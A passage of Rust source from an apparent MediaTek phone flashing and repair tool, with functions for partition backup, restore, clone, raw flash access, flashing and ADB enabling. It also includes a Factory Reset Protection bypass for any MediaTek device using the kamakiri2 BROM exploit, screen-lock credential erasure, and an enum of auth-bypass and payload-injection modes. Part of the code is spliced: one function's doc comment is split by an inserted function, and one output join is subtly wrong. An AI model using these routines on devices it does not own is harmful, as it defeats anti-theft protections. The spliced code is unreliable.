    session.jump_da(payload.addr).map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
            cmd: 0,
            sub: 0,
            reason: format!("JUMP_DA: {e}"),
        })
    })?;
    // Loader sync: 0xC0 arrives on the SAME connection (no re-enum).
    let sync = session.read_exact(1, Duration::from_secs(5)).map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
            "loader sync: {e}"
        )))
    })?;
    if sync.first() == Some(&0xC0) {
        out.push("Loader sync (0xC0) OK — DA is live".to_string());
    } else {
        out.push(format!(
            "warn: loader sync byte 0x{:02x} (expected 0xc0) — continuing",
            sync.first().copied().unwrap_or(0)
        ));
    }

    Ok(OpenedDa {
        da: DaSession::new_with_hw_code(session, hw),
        log: out,
        hw_code: hw,
        sbc,
        sla,
        daa,
        exploit_applied,
    })
}

/// Wrapper that keeps the historic behavior: the exploit is allowed.
fn open_da_session(target: &str, da_spec: &str) -> Result<OpenedDa> {
    open_da_session_with(target, da_spec, true)
}

/// `mtk-frp-brom <target> <da_dir>` — FRP bypass for ANY MediaTek device via
/// BROM with NO user-supplied DA: parses the bundled mtkclient DA containers
/// (V5/V6, GPLv3, attributed in mtk_daloader.rs), picks the entry for the
/// chip's dacode, uploads it (kamakiri2 first when the BROM is
/// SBC/SLA/DAA-protected so the unsigned DA isn't blocked), then erases the
/// lock partitions from the device GPT and reboots.
pub fn mtk_frp_brom_auto(
    target: &str,
    da_dir: &str,
    i_understand: bool,
) -> Result<String> {
    require_frp_confirmation(i_understand)?;
    let opened = open_da_session(target, da_dir)?;
    let da = opened.da;
    let mut out = opened.log;
    out.push("Resolving lock partitions from the device GPT...".to_string());
    da.frp_bypass(None, true, i_understand)
        .map_err(|e| BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(e)))?;
    out.push(
        "Lock partitions cleared (frp/nvdata/metadata/persistent/protect/keystore).".to_string(),
    );
    let _ = da.reboot(0);
    out.push("Device rebooted to normal mode.".to_string());
    Ok(out.join("\n"))
}

/// `mtk-backup-gpt <target> <da_spec> <out_dir>` — dump every partition in
/// the device GPT (zero-size entries skipped) plus a `manifest.json` of
/// name/offset/size/sha256. `da_spec` is `auto` (bundled containers), a `.bin`
/// DA, or a directory of bundled containers.
pub fn mtk_backup_gpt(target: &str, da_spec: &str, out_dir: &str) -> Result<String> {
    let opened = open_da_session(target, da_spec)?;
    let da = opened.da;
    let mut out = opened.log;
    let parts = da.list_gpt().map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
            "read device GPT: {e}"
        )))
    })?;
    let plan = plan_backup(&parts)?;
    let out_path = Path::new(out_dir);
    ensure_dir(out_path)?;

    let mut manifest: Vec<serde_json::Value> = Vec::new();
    let mut dumped_bytes: u64 = 0;
    let mut failed: Vec<String> = Vec::new();
    out.push(format!(
        "Backing up {} partition(s) to {}...",
        plan.len(),
        out_path.display()
    ));
    for (name, start, size) in &plan {
        if name.contains('/') || name.contains('\\') || name.contains("..") {
            return Err(BridgeError::InvalidArgument(format!(
                "unsafe partition name in device GPT: {name:?}"
            )));
        }
        let file_name = format!("{name}.img");
        let file = out_path.join(&file_name);
        println!("Backing up {name} (offset 0x{start:x}, {size} bytes) -> {file_name}...");
        if let Err(e) = da.read_partition(name, *start, *size, &file.to_string_lossy()) {
            let msg = format!("{name}: {e}");
            println!("FAILED {msg}");
            failed.push(msg);
            continue;
        }
        let dumped = fs::metadata(&file).map(|m| m.len()).unwrap_or(0);
        if dumped == 0 {
            let msg = format!("{name}: partition read produced 0 bytes");
            println!("FAILED {msg}");
            failed.push(msg);
            continue;
        }
        dumped_bytes += dumped;
        let sha256 = match crate::util::sha256_file(&file) {
            Ok(h) => h,
            Err(e) => {
                let msg = format!("{name}: sha256: {e}");
                println!("FAILED {msg}");
                failed.push(msg);
                continue;
            }
        };
        manifest.push(serde_json::json!({
            "name": name,
            "offset": start,
            "size": size,
            "sha256": sha256,
            "file": file_name,
        }));
    }

    if dumped_bytes == 0 || manifest.is_empty() {
        return Err(BridgeError::Firmware(
            crate::error::FirmwareError::ImageCorrupt(format!(
                "backup dumped 0 bytes (failures: {})",
                if failed.is_empty() {
                    "none".to_string()
                } else {
                    failed.join("; ")
                }
            )),
        ));
    }

    let manifest_path = out_path.join("manifest.json");
    let doc = serde_json::json!({
        "target": target,
        "partition_count": manifest.len(),
        "total_bytes": dumped_bytes,
        "partitions": manifest,
    });
    fs::write(
        &manifest_path,
        serde_json::to_vec_pretty(&doc)
            .map_err(|e| BridgeError::Internal(format!("manifest: {e}")))?,
    )
    .map_err(|e| BridgeError::Io(format!("write {}: {e}", manifest_path.display())))?;

    out.push(format!(
        "Backup complete: {} partition(s), {} bytes, manifest {}",
        manifest.len(),
        dumped_bytes,
        manifest_path.display()
    ));
    if !failed.is_empty() {
        out.push(format!("FAILED partitions: {}", failed.join("; ")));
    }
    let _ = da.reboot(0);
    out.push("Device rebooted to normal mode.".to_string());
    if !failed.is_empty() {
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!(
                    "backup incomplete: {} partition(s) failed ({})",
                    failed.len(),
                    failed.join("; ")
                ),
            },
        ));
    }
    Ok(out.join("\n"))
}

/// One entry of a `mtk-backup-gpt` `manifest.json`.
#[derive(Debug, Clone, PartialEq)]
pub(crate) struct RestoreEntry {
    pub name: String,
    pub offset: u64,
    pub size: u64,
    pub sha256: String,
    pub file: String,
}

/// Parse and validate a `manifest.json` written by `mtk-backup-gpt`.
/// `only` (comma-separated names) restricts the plan; an `--only` name that
/// is not in the manifest is an error, not a silent skip. Pure so the
/// contract is testable without a device.
pub(crate) fn plan_restore(
    manifest_json: &str,
    only: Option<&str>,
) -> std::result::Result<Vec<RestoreEntry>, String> {
    let doc: serde_json::Value = serde_json::from_str(manifest_json)
        .map_err(|e| format!("manifest.json is not valid JSON: {e}"))?;
    let rows = doc["partitions"]
        .as_array()
        .ok_or("manifest.json has no 'partitions' array (not an mtk-backup-gpt manifest)?")?;
    let mut plan = Vec::new();
    for row in rows {
        let name = row["name"].as_str().unwrap_or_default().to_string();
        if name.is_empty() {
            return Err("manifest entry without a partition name".to_string());
        }
        if name.contains('/') || name.contains('\\') || name.contains("..") {
            return Err(format!("unsafe partition name in manifest: {name:?}"));
        }
        let file = row["file"].as_str().unwrap_or_default().to_string();
        if file.is_empty() {
            return Err(format!("{name}: manifest entry without a file name"));
        }
        plan.push(RestoreEntry {
            name,
            offset: row["offset"].as_u64().unwrap_or(0),
            size: row["size"].as_u64().unwrap_or(0),
            sha256: row["sha256"].as_str().unwrap_or_default().trim().to_string(),
            file,
        });
    }
    if plan.is_empty() {
        return Err("manifest lists no partitions".to_string());
    }
    if let Some(only) = only.map(str::trim).filter(|s| !s.is_empty()) {
        let wanted: Vec<&str> = only.split(',').map(str::trim).filter(|s| !s.is_empty()).collect();
        let mut picked = Vec::new();
        for want in &wanted {
            match plan.iter().find(|e| &e.name == want) {
                Some(entry) => picked.push(entry.clone()),
                None => {
                    return Err(format!(
                        "--only names '{want}' but the manifest has no such partition (have: {})",
                        plan.iter().map(|e| e.name.as_str()).collect::<Vec<_>>().join(", ")
                    ))
                }
            }
        }
        plan = picked;
    }
    Ok(plan)
}

/// In-place guarantee: the backup's geometry must still match the device —
/// same partition name, same start offset, same size. A GPT that drifted
/// (repartition, different model) would silently scatter the image across the
/// wrong layout, which is exactly the "restore" that bricks.
pub(crate) fn restore_geometry_ok(
    entry: &RestoreEntry,
    gpt: &[(String, u64, u64)],
) -> std::result::Result<(), String> {
    let (_, start, size) = gpt
        .iter()
        .find(|(n, _, _)| *n == entry.name)
        .ok_or_else(|| format!("{}: partition no longer exists on the device", entry.name))?;
    if *start != entry.offset || *size != entry.size {
        return Err(format!(
            "{}: device geometry drifted (backup: start 0x{:x}, {} bytes; device: start 0x{:x}, {} bytes) — refusing an out-of-place restore",
            entry.name, entry.offset, entry.size, start, size
        ));
    }
    Ok(())
}

/// Validate one restore entry against the backup directory: the image must
/// exist, its size must equal the manifest size, and its sha256 must match.
pub(crate) fn restore_image_ok(
    backup_dir: &Path,
    entry: &RestoreEntry,
) -> std::result::Result<(), String> {
    let path = backup_dir.join(&entry.file);
    if !path.is_file() {
        return Err(format!("{}: image {} is missing", entry.name, path.display()));
    }
    let actual_size = fs::metadata(&path).map(|m| m.len()).map_err(|e| {
        format!("{}: stat {}: {e}", entry.name, path.display())
    })?;
    if actual_size != entry.size {
        return Err(format!(
            "{}: image is {} bytes, manifest says {} — refusing",
            entry.name, actual_size, entry.size
        ));
    }
    if !entry.sha256.is_empty() {
        let actual = crate::util::sha256_file(&path)
            .map_err(|e| format!("{}: sha256: {e}", entry.name))?;
        if !actual.eq_ignore_ascii_case(&entry.sha256) {
            return Err(format!(
                "{}: backup image sha256 mismatch ({} != {}) — the backup is corrupt, refusing",
                entry.name, actual, entry.sha256
            ));
        }
    }
    Ok(())
}

/// `mtk-restore-gpt <target> <da_spec> <backup_dir> [--only a,b] [--dry-run]
/// [--no-verify]` — write previously backed-up partition images back to the
/// same partitions, in place. Refuses without `--i-understand` (destructive),
/// refuses any geometry drift between the manifest and the live GPT, verifies
/// each image against the manifest sha256 before writing, and verifies the
/// write by reading back unless `--no-verify`.
pub fn mtk_restore_gpt(
    target: &str,
    da_spec: &str,
    backup_dir: &str,
    only: Option<&str>,
    dry_run: bool,
    i_understand: bool,
    no_verify: bool,
) -> Result<String> {
    if !dry_run && !i_understand {
        return Err(BridgeError::InvalidArgument(
            "refusing to restore without --i-understand (this rewrites partitions); \
             add --dry-run to inspect only"
                .to_string(),
        ));
    }
    let dir = Path::new(backup_dir);
    if !dir.is_dir() {
        return Err(BridgeError::InvalidArgument(format!(
            "backup directory not found: {backup_dir}"
        )));
    }
    let manifest_path = dir.join("manifest.json");
    let manifest = fs::read_to_string(&manifest_path)
        .map_err(|e| BridgeError::Io(format!("read {}: {e}", manifest_path.display())))?;
    let plan = plan_restore(&manifest, only).map_err(BridgeError::InvalidArgument)?;

    // Validate every image against the manifest BEFORE touching the device:
    // a corrupt backup must fail before any partition is rewritten.
    for entry in &plan {
        restore_image_ok(dir, entry).map_err(BridgeError::InvalidArgument)?;
    }

    let opened = open_da_session(target, da_spec)?;
    let da = opened.da;
    let mut out = opened.log;
    let gpt = da.list_gpt().map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
            "read device GPT: {e}"
        )))
    })?;

    // The in-place check runs against the LIVE device before any write.
    let mut eligible: Vec<&RestoreEntry> = Vec::new();
    let mut refused: Vec<String> = Vec::new();
    for entry in &plan {
        match restore_geometry_ok(entry, &gpt) {
            Ok(()) => eligible.push(entry),
            Err(reason) => refused.push(reason),
        }
    }
    if eligible.is_empty() {
        return Err(BridgeError::InvalidArgument(format!(
            "no restorable partition: {}",
            refused.join("; ")
        )));
    }

    let total: u64 = eligible.iter().map(|e| e.size).sum();
    out.push(format!(
        "{} {} partition(s), {} bytes{}",
        if dry_run { "Would restore" } else { "Restoring" },
        eligible.len(),
        total,
        if only.is_some() { " (--only)" } else { "" },
    ));
    let mut restored = 0usize;
    let mut failed: Vec<String> = Vec::new();
    for entry in &eligible {
        let path = dir.join(&entry.file);
        if dry_run {
            out.push(format!(
                "  {} <- {} ({} bytes @0x{:x}) [dry-run, not written]",
                entry.name,
                path.display(),
                entry.size,
                entry.offset
            ));
            continue;
        }
        println!("Restoring {} ({} bytes @0x{:x})...", entry.name, entry.size, entry.offset);
        if let Err(e) = da.write_partition(&entry.name, entry.offset, &path.to_string_lossy()) {
            let msg = format!("{}: write: {e}", entry.name);
            println!("FAILED {msg}");
            failed.push(msg);
            continue;
        }
        if !no_verify {
            // Verify by reading back to a temp file and comparing sha256 to
            // the manifest (the backup image itself was already hashed, so
            // this checks the device, not the file).
            let readback = std::env::temp_dir().join(format!(
                "fp_restore_{}_{}.img",
                std::process::id(),
                entry.name.replace(['/', '\\'], "_")
            ));
            let verify = (|| -> std::result::Result<(), String> {
                da.read_partition(&entry.name, entry.offset, entry.size, &readback.to_string_lossy())?;
                let actual = crate::util::sha256_file(&readback)
                    .map_err(|e| format!("read-back sha256: {e}"))?;
                if !actual.eq_ignore_ascii_case(&entry.sha256) {
                    return Err(format!(
                        "read-back sha256 mismatch ({} != {}) — the write did not land intact",
                        actual, entry.sha256
                    ));
                }
                Ok(())
            })();
            let _ = fs::remove_file(&readback);
            if let Err(e) = verify {
                let msg = format!("{}: VERIFY FAILED: {e}", entry.name);
                println!("FAILED {msg}");
                failed.push(msg);
                continue;
            }
        }
        restored += 1;
        out.push(format!("  {} restored{}", entry.name, if no_verify { "" } else { " + verified" }));
    }

    if dry_run {
        out.push("Dry-run complete: nothing was written.".to_string());
        if !refused.is_empty() {
            out.push(format!("Refused (geometry drift): {}", refused.join("; ")));
        }
        return Ok(out.join("\n"));
    }
    if !refused.is_empty() {
        out.push(format!("Refused (geometry drift): {}", refused.join("; ")));
    }
    if restored == 0 {
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("restore wrote nothing (failures: {})", failed.join("; ")),
            },
        ));
    }
    out.push(format!(
        "Restore complete: {} partition(s) written{}{}",
        restored,
        if no_verify { "" } else { " and verified" },
        if failed.is_empty() {
            String::new()
        } else {
            format!(", FAILED: {}", failed.join("; "))
        }
    ));
    if !failed.is_empty() {
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!(
                    "restore incomplete: {} partition(s) failed ({})",
                    failed.len(),
                    failed.join("; ")
                ),
            },
        ));
    }
    Ok(out.join("\n"))
}

/// Clone eligibility, pure: source and destination must differ and the
/// destination must be at least as large as the source.
pub(crate) fn clone_size_ok(
    src: &str,
    src_size: u64,
    dst: &str,
    dst_size: u64,
) -> std::result::Result<(), String> {
    if src.eq_ignore_ascii_case(dst) {
        return Err(format!("source and destination are the same partition ({src})"));
    }
    if dst_size < src_size {
        return Err(format!(
            "{dst} ({dst_size} bytes) is smaller than {src} ({src_size} bytes) — refusing to truncate"
        ));
    }
    Ok(())
}

/// `mtk-clone-part <target> <da_spec> <src> <dst> [--dry-run] [--no-verify]` —
/// copy one partition's content to another on the same device (e.g. clone a
/// known-good `nvdata` over a corrupt one). Destructive to the destination:
/// refuses without `--i-understand`, refuses truncation and same-partition
/// clones, dumps the source to a temp image first, and verifies the write by
/// reading the destination back.
pub fn mtk_clone_part(
    target: &str,
    da_spec: &str,
    src: &str,
    dst: &str,
    dry_run: bool,
    i_understand: bool,
    no_verify: bool,
) -> Result<String> {
    if !dry_run && !i_understand {
        return Err(BridgeError::InvalidArgument(
            "refusing to clone without --i-understand (this overwrites the destination \
             partition); add --dry-run to inspect only"
                .to_string(),
        ));
    }
    for name in [src, dst] {
        if name.contains('/') || name.contains('\\') || name.contains("..") {
            return Err(BridgeError::InvalidArgument(format!(
                "unsafe partition name: {name:?}"
            )));
        }
    }
    let opened = open_da_session(target, da_spec)?;
    let da = opened.da;
    let mut out = opened.log;
    let gpt = da.list_gpt().map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
            "read device GPT: {e}"
        )))
    })?;
    let (src_start, src_size) = gpt
        .iter()
        .find(|(n, _, _)| n == src)
        .map(|(_, s, z)| (*s, *z))
        .ok_or_else(|| BridgeError::InvalidArgument(format!("{src}: not in the device GPT")))?;
    let (dst_start, dst_size) = gpt
        .iter()
        .find(|(n, _, _)| n == dst)
        .map(|(_, s, z)| (*s, *z))
        .ok_or_else(|| BridgeError::InvalidArgument(format!("{dst}: not in the device GPT")))?;
    clone_size_ok(src, src_size, dst, dst_size).map_err(BridgeError::InvalidArgument)?;
    check_write_fits(dst, dst_start, src_size, dst_start, dst_size).map_err(|e| {
        BridgeError::InvalidArgument(format!("clone does not fit: {e}"))
    })?;

    if src_size == 0 {
        return Err(BridgeError::InvalidArgument(format!(
            "{src} is 0 bytes in the GPT — nothing to clone"
        )));
    }

    // Stage the source through a temp image so the clone is a true copy of
    // what the device returns (and so a read failure costs nothing).
    let staging = std::env::temp_dir().join(format!(
        "fp_clone_{}_{}_to_{}.img",
        std::process::id(),
        src,
        dst
    ));
    out.push(format!(
        "Reading {src} ({} bytes @0x{src_start:x})...",
        src_size
    ));
    da.read_partition(src, src_start, src_size, &staging.to_string_lossy())
        .map_err(|e| {
            BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
                cmd: 0xF1,
                sub: 0,
                reason: format!("read {src}: {e}"),
            })
        })?;
    let staged_len = fs::metadata(&staging)
        .map(|m| m.len())
        .map_err(|e| BridgeError::Io(format!("stat {}: {e}", staging.display())))?;
    if staged_len != src_size {
        let _ = fs::remove_file(&staging);
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::CommandFailed {
                cmd: 0xF1,
                sub: 0,
                reason: format!(
                    "{src}: read returned {} of {} bytes",
                    staged_len, src_size
                ),
            },
        ));
    }
    let staged_sha = crate::util::sha256_file(&staging)
        .map_err(|e| BridgeError::Io(format!("sha256 {}: {e}", staging.display())))?;

    if dry_run {
        let _ = fs::remove_file(&staging);
        out.push(format!(
            "Would write {src} -> {dst} ({} bytes @0x{dst_start:x}) [dry-run, not written]",
            src_size
        ));
        return Ok(out.join("\n"));
    }

    println!("Writing {dst} ({} bytes @0x{dst_start:x})...", src_size);
    let write_result = da.write_partition(dst, dst_start, &staging.to_string_lossy());
    if let Err(e) = write_result {
        let _ = fs::remove_file(&staging);
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::CommandFailed {
                cmd: 0xF2,
                sub: 0,
                reason: format!("write {dst}: {e}"),
            },
        ));
    }

    if !no_verify {
        let readback = std::env::temp_dir().join(format!(
            "fp_clone_verify_{}_{}.img",
            std::process::id(),
            dst
        ));
        let verify = (|| -> std::result::Result<(), String> {
            da.read_partition(dst, dst_start, src_size, &readback.to_string_lossy())?;
            let actual = crate::util::sha256_file(&readback)
                .map_err(|e| format!("read-back sha256: {e}"))?;
            if !actual.eq_ignore_ascii_case(&staged_sha) {
                return Err(format!(
                    "read-back sha256 mismatch ({} != {}) — the clone did not land intact",
                    actual, staged_sha
                ));
            }
            Ok(())
        })();
        let _ = fs::remove_file(&readback);
        if let Err(e) = verify {
            let _ = fs::remove_file(&staging);
            return Err(BridgeError::Protocol(
                crate::error::ProtocolError::CommandFailed {
                    cmd: 0,
                    sub: 0,
                    reason: format!("clone verify FAILED: {e}"),
                },
            ));
        }
    }
    let _ = fs::remove_file(&staging);
    out.push(format!(
        "Clone complete: {src} -> {dst} ({} bytes){}",
        src_size,
        if no_verify { "" } else { ", verified" }
    ));
    Ok(out.join("\n"))
}

/// `mtk-flash-auto <target> <folder> [--scatter <path>] [--da <spec>]` —
/// discover the scatter in a firmware folder (unless given), bring up the DA
/// `mtk-raw-read <target> <da> <offset> <length> <out>` — read an arbitrary
/// absolute flash range. The range is planned against the device GPT and read
/// piecewise through the DA's READ_PARTITION command (name + absolute start),
/// so no new/undocumented DA command is needed. Read-only and safe to run.
pub fn mtk_raw_read(
    target: &str,
    da_spec: &str,
    offset: u64,
    length: u64,
    out_path: &str,
) -> Result<String> {
    let opened = open_da_session(target, da_spec)?;
    let da = opened.da;
    let mut out = opened.log;
    let data = da.read_region(offset, length).map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
            "raw read 0x{offset:x}+{length}: {e}"
        )))
    })?;
    fs::write(out_path, &data)
        .map_err(|e| BridgeError::Io(format!("write {out_path}: {e}")))?;
    out.push(format!(
        "Raw read complete: 0x{offset:x}..0x{:x} ({} bytes) -> {out_path}",
        offset.saturating_add(length),
        data.len()
    ));
    Ok(out.join("\n"))
}

/// `mtk-raw-write <target> <da> <offset> <file>` — write an arbitrary absolute
/// flash range from a file. EXPERIMENTAL and destructive: the range is planned
/// against the GPT first (gaps/unknown regions are refused), and the caller is
/// expected to have confirmed the offset and image. Use `mtk-raw-read` to back
/// up the same range first.
pub fn mtk_raw_write(
    target: &str,
    da_spec: &str,
    offset: u64,
    file_path: &str,
) -> Result<String> {
    let data = fs::read(file_path)
        .map_err(|e| BridgeError::Io(format!("read {file_path}: {e}")))?;
    if data.is_empty() {
        return Err(BridgeError::InvalidArgument(format!(
            "refusing to write an empty file: {file_path}"
        )));
    }
    let opened = open_da_session(target, da_spec)?;
    let da = opened.da;
    let mut out = opened.log;
    da.write_region(offset, &data).map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
            cmd: 0xF2,
            sub: 0,
            reason: format!("raw write 0x{offset:x}+{}: {e}", data.len()),
        })
    })?;
    out.push(format!(
        "Raw write complete: {} bytes @0x{offset:x} from {file_path}",
        data.len()
    ));
    Ok(out.join("\n"))
}

/// `mtk-da2-upload <target> <da1> <da2>` — upload a second-stage DA over an
/// already-live first-stage DA. EXPERIMENTAL: reuses the DA's SEND_DA/JUMP_DA
/// path; derived from mtkclient and not verified on hardware here.
pub fn mtk_da2_upload(target: &str, da1: &str, da2: &str) -> Result<String> {
    let opened = open_da_session(target, da1)?;
    let mut da = opened.da;
    let mut out = opened.log;
    da.upload_da(da2, 0).map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
            cmd: 0xD7,
            sub: 0,
            reason: format!("DA stage2 upload: {e}"),
        })
    })?;
    out.push(format!("DA stage2 uploaded from {da2}"));
    Ok(out.join("\\n"))
}

/// (bundled by default) and flash every image present. Boot-area entries are
/// skipped, sparse/LZ4 images are normalized, and A/B slot names fall back to
/// `<name>_a` / `<name>_b` when the plain name is absent from the GPT.
pub fn mtk_flash_auto(
    target: &str,
    folder: &str,
    scatter: Option<&str>,
    da_spec: Option<&str>,
    opts: &FlashOptions,
) -> Result<String> {
    let dir = Path::new(folder);
    if !dir.is_dir() {
        return Err(BridgeError::InvalidArgument(format!(
            "firmware folder not found: {folder}"
        )));
    }
    let scatter_path = match scatter {
        Some(path) => {
            let p = Path::new(path);
            if !p.is_file() {
                return Err(BridgeError::InvalidArgument(format!(
                    "scatter file not found: {path}"
                )));
            }
            p.to_path_buf()
        }
        None => discover_scatter(dir)?,
    };
    let scatter_file = ScatterFile::parse(&scatter_path.to_string_lossy())
        .map_err(BridgeError::InvalidArgument)?;
    scatter_file.print_summary();

    let opened = open_da_session(target, da_spec.unwrap_or("auto"))?;
    let da = opened.da;
    let mut out = opened.log;
    out.push(format!(
        "Flashing from {} (scatter {})...",
        folder,
        scatter_path.display()
    ));
    da.flash_firmware_opts(&scatter_file, folder, opts)
        .map_err(|e| {
            BridgeError::Protocol(crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!("flash: {e}"),
            })
        })?;
    out.push("All available partition images flashed.".to_string());
    let _ = da.reboot(0);
    out.push("Device rebooted to normal mode.".to_string());
    Ok(out.join("\n"))
}

/// `mtk-screen-lock <target> <da_spec> [--wipe-userdata]` — erase the
/// screen-lock credential stores by GPT name. `--wipe-userdata` adds
/// userdata/cache/nvdata (factory-reset grade). `frp` is never touched.
pub fn mtk_screen_lock(target: &str, da_spec: &str, wipe_userdata: bool) -> Result<String> {
    let opened = open_da_session(target, da_spec)?;
    let da = opened.da;
    let mut out = opened.log;
    let parts = da.list_gpt().map_err(|e| {
        BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
            "read device GPT: {e}"
        )))
    })?;
    let names: Vec<&str> = parts.iter().map(|(n, _, _)| n.as_str()).collect();
    let wanted = screen_lock_partitions(wipe_userdata);
    let present: Vec<&str> = wanted
        .iter()
        .copied()
        .filter(|name| names.contains(name))
        .collect();
    if present.is_empty() {
        return Err(BridgeError::InvalidArgument(format!(
            "no lock partitions found in the device GPT (looked for: {})",
            wanted.join(", ")
        )));
    }
    out.push(format!(
        "Erasing {} lock partition(s){}",
        present.len(),
        if wipe_userdata {
            " including userdata/cache/nvdata (FACTORY RESET: all user data will be lost)"
        } else {
            ""
        }
    ));
    let mut erased = Vec::new();
    let mut failed = Vec::new();
    for name in &present {
        println!("Erasing {name}...");
        if da.format_partition(name).is_ok() || da.zero_fill_partition(name).is_ok() {
            erased.push(*name);
        } else {
            failed.push(*name);
        }
    }
    if erased.is_empty() {
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::CommandFailed {
                cmd: 0,
                sub: 0,
                reason: format!(
                    "no lock partition could be erased (failed: {})",
                    failed.join(", ")
                ),
            },
        ));
    }
    out.push(format!(
        "Erased: {}{}",
        erased.join(", "),
        if failed.is_empty() {
            String::new()
        } else {
            format!("; FAILED: {}", failed.join(", "))
        }
    ));
    let _ = da.reboot(0);
    out.push("Device rebooted to normal mode.".to_string());
    Ok(out.join("\n"))
}

/// `mtk-adb-enable` — patch the boot image ramdisk properties for ADB (and
/// optionally disable AVB on vbmeta), writing through the DA with the same
/// safety rails as a flash: pre-write dump, verify-after-write, checkpoint
/// and dry-run.
pub fn mtk_adb_enable_opts(
    target: &str,
    da_spec: &str,
    scatter_path: &str,
    opts: &AdbEnableOptions,
) -> Result<String> {
    let opened = open_da_session(target, da_spec)?;
    let mut da = opened.da;
    let mut out = opened.log;

    // Same packet sizing as the flash flow: large boot images are written
    // with the configured chunk size instead of the hard-coded default.
    let ctx = crate::config::app_config_for_operation(None);
    let pkt = crate::config::mtk_packet_size(&ctx.mtk);
    da.set_packet_size(pkt);
    out.push(format!("Packet size: {pkt} bytes"));

    let scatter = ScatterFile::parse(scatter_path)?;
    out.push(format!(
        "Scatter: {}{} ({} partitions)",
        scatter.project,
        if scatter.platform.is_empty() {
            String::new()
        } else {
            format!(" [{}]", scatter.platform)
        },
        scatter.entries.len()
    ));

    let report = da.enable_adb(&scatter, opts)?;
    if opts.reboot && !opts.dry_run {
        da.reboot(0)?;
        out.push("Device rebooted to normal mode.".to_string());
    }
    out.push(report);
    Ok(out.join("\n"))
}

/// Stable no-flag entry point. The CLI calls `mtk_adb_enable_opts` so it can
/// pass the parsed options; this wrapper keeps the previous API working.
#[allow(dead_code)] // kept as the stable one-arg API; the CLI uses `_opts`.
pub fn mtk_adb_enable(target: &str, da_path: &str, scatter_path: &str) -> Result<String> {
    mtk_adb_enable_opts(target, da_path, scatter_path, &AdbEnableOptions::default())
}

pub fn mtk_reboot(target: &str, da_path: &str, mode: u8) -> Result<String> {
    let devices = usb::collect_devices(None)?;
    let dev = devices
        .iter()
        .find(|d| is_mtk_vid(d.vid) && format!("{}:{}", d.bus, d.address) == target)
        .ok_or("MTK device not found")?;

    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;

    let mut da_session = DaSession::new(session);
    da_session.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip
    da_session.reboot(mode)?;

    Ok(serde_json::json!({"status": "reboot sent", "mode": mode}).to_string())
}

// ============================================================================
// MTK BYPASS / AUTH BYPASS / EMERGENCY MODES
//
// There is no vendor/mtkclient DA command for factory mode, dealer mode,
// bootloader unlock, FRP erase or secure-config writing. Nothing here may
// report success for those: a command echo is not proof the device did it.
// ============================================================================

/// MTK Security bypass modes
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum MtkBypassMode {
    /// Standard DA auth (default)
    Standard,
    /// BROM exploit (CVE-2019-xxxx, CVE-2020-xxxx, etc.)
    BromExploit,
    /// DA auth bypass (patch DA in memory)
    DaAuthBypass,
    /// Emergency/Download mode (EDL equivalent for MTK)
    EmergencyMode,
    /// SLA (Security Lock Authentication) bypass
    SlaBypass,
    /// Custom payload injection
    CustomPayload(String),
}

/// Bypass configuration
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MtkBypassConfig {
    pub mode: MtkBypassMode,
    pub payload_path: Option<String>,
    pub target_addr: Option<u32>,
    pub skip_auth: bool,
    pub force_preloader: bool,
}

impl Default for MtkBypassConfig {
    fn default() -> Self {
        MtkBypassConfig {
            mode: MtkBypassMode::Standard,
            payload_path: None,
            target_addr: None,
            skip_auth: false,
            force_preloader: true,
        }
    }
}

/// Detect Emergency/Download mode (MTK equivalent of EDL)
pub fn mtk_detect_emergency_mode() -> Result<String> {
    let devices = usb::collect_devices(None)?;
    let mut emergency_devices = Vec::new();

    for d in devices.iter().filter(|d| is_mtk_vid(d.vid)) {
        let (stage, _) = boot_stage_for(d.pid);
        // Emergency mode PIDs: 0x0003 (BROM), 0x2000/0x2001 (preloader) — plus
        // 0x0001/0x0002 full-access variants on some boards.
        // Some devices show 0x0001, 0x0002 in emergency mode
        let is_emergency = crate::mtk::is_mtk_flashing_stage(d.pid)
            || matches!(d.pid, 0x0001 | 0x0002);

        if is_emergency
            || d.product.as_ref().map_or(false, |p| {
                p.to_lowercase().contains("emergency")
                    || p.to_lowercase().contains("download")
                    || p.to_lowercase().contains("brom")
            })
        {
            emergency_devices.push(serde_json::json!({
                "bus": d.bus,
                "address": d.address,
                "pid": format!("0x{:04X}", d.pid),
                "stage": stage,
                "product": d.product,
                "manufacturer": d.manufacturer,
            }));
        }
    }

    Ok(serde_json::json!({"emergency_devices": emergency_devices}).to_string())
}

/// MTK BROM Exploit / Auth Bypass
///
/// The engine is selected by the per-SoC table: kamakiri2 (CVE-2020-11152) for
/// modern SoCs, bypass_utility for pre-2020 chips. A caller-supplied custom
/// payload path is also supported. The per-SoC CVE *names* below refer to
/// payloads this engine still does not ship and fail explicitly rather than
/// reporting success.
pub fn mtk_brom_exploit(
    target: &str,
    exploit_type: &str,
    payload_path: Option<&str>,
) -> Result<String> {
